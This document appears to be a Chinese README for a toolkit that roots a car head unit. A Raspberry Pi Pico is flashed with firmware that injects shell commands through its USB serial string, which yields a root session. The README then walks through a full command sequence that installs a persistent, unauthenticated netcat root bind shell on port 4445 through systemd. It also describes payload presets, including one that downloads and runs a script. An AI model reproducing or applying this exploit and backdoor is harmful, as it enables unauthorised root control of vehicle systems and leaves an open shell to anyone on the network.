# Pico 取 root shell —— 使用说明（2026-11-21 更新）

> 流程主线：**Pico（4444 载荷）拿到一次 root 会话 → 在这一次会话内完成固化 →
> 之后车机 4445 端口常驻 root shell（开机自启、断线自动重绑），Pico 可拔掉。**

---

## ⭐ 2026-11-21 更新说明（先读）

1. **固化已完成**：本台车机 `/etc/rootshell.sh` + `rootshell.service`（systemd 开机自启）
   已部署，常驻监听 **4445**，日常连接直接连 4445，**不需要 Pico、不需要重启**。
2. **端口分工固定不变**：
   - **4444** —— Pico 载荷专用（拿一次性 root 会话，用于首次固化或应急修复）
   - **4445** —— 常驻服务（固化完成后日常使用）
3. **触发注入必须彻底断电重启**（熄火锁车 10 秒以上再上电）。
   软重启（长按电源）不断 USB 电，USB 不重新枚举，注入不触发。
4. **IP 不固定**：换电脑热点或换车机后 IP 会变，连接前务必按第一章方法重新查 IP。
5. 监听结构的正确/错误写法与全部时序坑：见 **`nc监听注意事项.md`**（本次新增）。

---

## 一、准备

### 1.1 硬件

| 物品 | 说明 |
|------|------|
| Raspberry Pi Pico | 首次固化 / 应急修复时需要 |
| USB 数据线 | 必须能传数据（不是纯充电线） |
| 电脑 | 与车机在同一 WiFi / 热点 |

### 1.2 网络

```
车机与电脑必须能互相访问（同一路由器 / 电脑开热点）
⚠️ IP 不固定：换电脑、换热点、换车机之后都会变，每次连接前重新查。

查法：
  Windows：arp -a        （看对应网段接口下已连接的设备）
  路由器后台：看已连接设备
  例如 192.168.137.25（仅为示例，以实际查到的为准）
```

### 1.3 软件

```
Python 3（运行连接工具）
本包 tools/ 目录下的脚本
```

---

## 二、固件烧录

### 2.1 固件文件

```
firmware/S2_4444_等同P1.uf2        主用固件（4444 端口载荷）
SHA256 = A3A656559EDEBB2EA1BC3345AD58AEF5D8B4BE653B2819C5179A63BA46C599A8
```

### 2.2 烧录步骤

```
1. 按住 Pico 板上的 BOOTSEL 按钮不放
2. 插到电脑 USB
3. 松开 BOOTSEL
4. 电脑出现一个名为 RPI-RP2 的 U 盘（Windows 常见为 E:）
5. 把 S2_4444_等同P1.uf2 复制进这个盘
6. 盘自动消失 = 烧录完成，Pico 已重启进入固件
```

### 2.3 烧录成功的样子

```
Pico 重新枚举为一个 USB 串行设备
设备 ID 里能看到注入载荷的文本（Windows 会把特殊字符显示成下划线）
```

命令行确认（Windows）：

```powershell
Get-PnpDevice -PresentOnly | Where-Object { $_.InstanceId -match 'VID_0525' }
```

---

## 三、触发：插到车机并重启主机

```
① Pico 插到车机 USB 口，保持插着
② 彻底断电重启主机：熄火、锁车、等 10 秒以上再上电
   （软重启不断 USB 电 → USB 不重新枚举 → 注入不触发，实测踩过的坑）
③ 等 40 ~ 60 秒，系统启动完成
```

**关键：必须让 Pico 在车机冷启动时就插着。**

---

## 四、连接并拿 shell（4444，一次性会话）

### 4.1 一行命令

```bash
python -u tools/car_shell.py --ip <车机IP> "id"
```

### 4.2 指定车机 IP

```bash
python -u tools/car_shell.py --ip 192.168.137.25 "id"    # IP 以实际查到的为准
```

### 4.3 交互式 shell

```bash
python -u tools/car_shell.py --ip <车机IP>
```

### 4.4 一次执行多条命令

```bash
python -u tools/car_shell.py --ip <车机IP> "id" "uname -r" "mount -o remount,rw /" "ls /data"
```

看到下面这行就是成功：

```
uid=0(root) gid=0(root)
```

> **这一步拿到的是一次性会话**：所有固化动作必须在这之内一次做完（见第五章）。

---

## 五、固化：在这一次会话内完成（拿到权限后立刻做）

### 5.1 命令序列（按顺序执行，每步验证）

```sh
# ① 确认 root
id

# ② 根分区改可写（/etc 平时是只读的，重启后自动回到只读，每次都要重做）
mount -o remount,rw /

# ③ 写入常驻监听脚本（4445 端口，fifo 用 /tmp/p5，与载荷的 /tmp/f 隔离）
cat > /etc/rootshell.sh <<'EOS'
#!/bin/sh
while true; do
  rm -f /tmp/p5
  mkfifo /tmp/p5
  cat /tmp/p5 | /bin/sh | /bin/busybox nc -l -p 4445 >/tmp/p5
  sleep 1
done
EOS
chmod +x /etc/rootshell.sh

# ④ 回读校验（必须确认内容真的写进去了）
cat /etc/rootshell.sh

# ⑤ 写入 systemd 开机自启单元
cat > /etc/systemd/system/rootshell.service <<'EOS'
[Unit]
Description=root shell on 4445
After=network.target

[Service]
ExecStart=/bin/sh /etc/rootshell.sh
Restart=always
RestartSec=2

[Install]
WantedBy=multi-user.target
EOS

# ⑥ 启用并启动
systemctl daemon-reload
systemctl enable rootshell.service
systemctl start rootshell.service

# ⑦ 确认 4445 已监听
netstat -ltn | grep 4445
```

### 5.2 固化成功的标志

```
netstat 输出里出现：0.0.0.0:4445  LISTEN
```

之后**断开当前会话，重新连接 4445** 验证：

```bash
python -u tools/car_shell.py --ip <车机IP> --port 4445 "id"
```

再次看到 `uid=0(root) gid=0(root)` = 固化完成，**Pico 可以拔掉了**。

> 注意：本次连接期间 4444 上的一次性会话还在，4445 服务启动后两个端口并存；
> 断开 4444 会话后，4445 就是唯一的常驻入口。

---

## 六、日常使用（4445 常驻服务）

### 6.1 连接

```bash
python -u tools/car_shell.py --ip <车机IP> --port 4445 "id"
# 交互模式：
python -u tools/car_shell.py --ip <车机IP> --port 4445
```

> 4445 是常驻服务：断开后约 1 秒自动重绑，可立即重连，**不需要任何重启操作**。
> 连上后依然要等 4 秒再发命令（工具已内置）。

### 6.2 自动验证

```bash
# 4445 常驻服务验证（推荐）：
python -u tools/car_shell.py --ip <车机IP> --port 4445 "id"
# 看到 uid=0(root) 即 PASS

# verify.py 只能验证 4444 载荷端口（端口硬编码，不支持 --port 参数）：
python -u tools/verify.py --ip <车机IP>
```

---

## 七、必须知道的坑（最容易踩的五个）

### 坑 1：连上后必须等 4 秒

```
nc 接受连接后，cat|sh 管道链需要约 4 秒才稳定
立刻发命令 → 数据在管道里丢失 → 表现为"连上了但没输出"
car_shell.py / verify.py 已内置这个等待
```

### 坑 2：4444 会话是一次性的

```
4444（Pico 载荷）：一次性。断开即关闭，重来必须彻底断电重启。
4445（常驻服务） ：循环监听。断开自动重绑，可无限次连接。
任何一次 TCP 连接（包括 nc -z、端口扫描）都会消耗掉一次性会话。
所以：对 4444，要么正式连上去用，要么完全不碰。
```

### 坑 3：/etc 平时是只读的

```
根分区重启后自动回到只读（/proc/cmdline 里有 ro）
要在车机上写文件，每次会话都必须先：mount -o remount,rw /
并且写完必须 cat 回读校验，不能只看命令有没有报错。
```

### 坑 4：监听脚本结构不能写错

```
正确：cat /tmp/f | /bin/sh | /bin/busybox nc -l -p 4445 >/tmp/f
错误：nc -l -p 4444 <&3 >&3（nc 输入输出接同一 fifo 且没有 sh → 自环只回显）
详见 nc监听注意事项.md
```

### 坑 5：IP 不固定

```
换电脑热点、换车机、换路由器后 IP 都会变
每次连接前用 arp -a 或路由器后台重新查，工具里用 --ip 指定
```

---

## 八、排障

| 现象 | 原因 | 处理 |
|------|------|------|
| 4444 一直不开放 | Pico 没插在车机上 | 确认 Pico 在车机 USB 口 |
| 4444 一直不开放 | 主机没彻底断电重启 | 熄火锁车 10 秒以上再上电（软重启无效） |
| 4445 连不上 | 车机没开 / 不在同一网络 | ping 测试；`arp -a` 重新查 IP |
| 4445 连不上 | 服务异常 | 走第三、四章重拿 4444 会话，检查/重写 `/etc/rootshell.sh` 并 `systemctl restart rootshell` |
| 连上但只回显不执行 | 监听脚本结构错误（nc 自环） | 见 nc监听注意事项.md 第二节，用正确结构重写 |
| 连上但没任何输出 | 发命令太快 | 等 4 秒（用 car_shell.py） |
| 写 /etc 没生效 | 忘了 remount,rw | 会话里先 `mount -o remount,rw /`，写完回读校验 |
| 输出中文乱码 | 控制台编码 | `chcp 65001`；命令输出是纯 ASCII 不影响 |

---

## 九、拿到 shell 后常用命令

```sh
id                                    # 确认 root
uname -a                              # 内核信息
cat /proc/cmdline                     # 启动参数（注意 root=... ro）
mount -o remount,rw /                 # 根分区改为可写（写文件前必做）
df -h                                 # 磁盘空间
ls /data                              # 数据分区
netstat -ltn                          # 正在监听的端口
systemctl status rootshell            # 常驻服务状态
```

---

## 十、工具说明

### tools/car_shell.py

```
连接工具，已处理全部时序细节。

用法：
  python -u car_shell.py                                交互模式
  python -u car_shell.py --ip <IP> --port <端口> "命令"   批量执行

参数：
  --ip      车机 IP（IP 不固定，每次连接前重新查，用本参数指定）
  --port    端口：4444 = Pico 载荷会话；4445 = 常驻服务（默认 4444）
  --warmup  连上后等待秒数，默认 4.0（文档要求的握手等待，勿改小）
```

### tools/verify.py

```
自动验证：等待端口 → 等 4 秒 → 执行 id 等命令 → 判断是否 root
结果写入 tools/verify_result.txt
退出码：0=PASS，1=端口未开，2=连上但没拿到 root

用法：
  python -u verify.py --ip <车机IP>
  （固定验证 4444 载荷端口，端口硬编码，不支持 --port 参数）
  注意：4444 是一次性会话，验证会消耗它；
        验证 4445 常驻服务请用 car_shell.py --port 4445
```

### tools/build_inject.py

```
重新生成固件载荷（改载荷时才用）。

用法：
  python build_inject.py --preset 4444 输出.uf2
  python build_inject.py ";reboot;#" 输出.uf2

内置载荷：
  4444        → 4444 端口一次性 root shell（主用）
  4444clean   → 同上，先清理旧管道
  reboot      → ;reboot;#，验证注入通道（车机会重启）
  curl        → 从电脑下载脚本并执行

约束（脚本会检查）：
  · 载荷不能有空格（必须用 ${IFS} 代替）
  · 载荷长度 ≤ 115 字节
  · 以 ; 开头、;# 结尾（跳出 udev 拼接的 serial: 参数、注释掉 dev_path）
```

---

## 十一、文件清单（2026-11-21 更新后）

```
Pico取Root_交付包/
├── README.md                  ← 本文件（已更新）
├── nc监听注意事项.md           ← ★ 新增：监听正确写法、错误写法、全部时序坑
├── 技术细节.md                 ← 固件结构与载荷原理（监听章节已修正）
├── SHA256SUMS.txt             ← 全部文件校验值（已重新生成）
├── firmware/
│   ├── S2_4444_等同P1.uf2      ★ 主用固件（4444 载荷）
│   ├── S1_4444_带清理.uf2      备用（先清理旧管道）
│   ├── P3_nc_e_4444.uf2        备用参考
│   ├── 0_通道验证_重启.uf2      诊断用：插入后车机会重启 = 注入通道正常
│   └── mgrec.uf2               基础固件（构建用）
└── tools/
    ├── build_inject.py         固件构建器
    ├── car_shell.py            连接工具（含 4 秒握手）
    └── verify.py               自动验证
```

---

## 十二、最短流程（复制即用）

### 首次固化（Pico）：

```bash
# 1) 烧录 firmware/S2_4444_等同P1.uf2（BOOTSEL → RPI-RP2 盘 → 复制）
# 2) Pico 插到车机 USB 口 → 彻底断电重启车机（熄火锁车 10 秒以上）→ 等 60 秒
# 3) 拿一次性会话并按第五章完成固化
python -u tools/car_shell.py --ip <车机IP> "id"
```

### 日常（无 Pico）：

```bash
# 1) 查车机 IP（arp -a 或路由器后台），确认 ping 通
ping <车机IP>

# 2) 连接常驻 shell
python -u tools/car_shell.py --ip <车机IP> --port 4445 "id"
```

看到 `uid=0(root) gid=0(root)` 即完成。

### 撤销固化：

```sh
systemctl disable --now rootshell
rm -f /etc/rootshell.sh /etc/systemd/system/rootshell.service
```
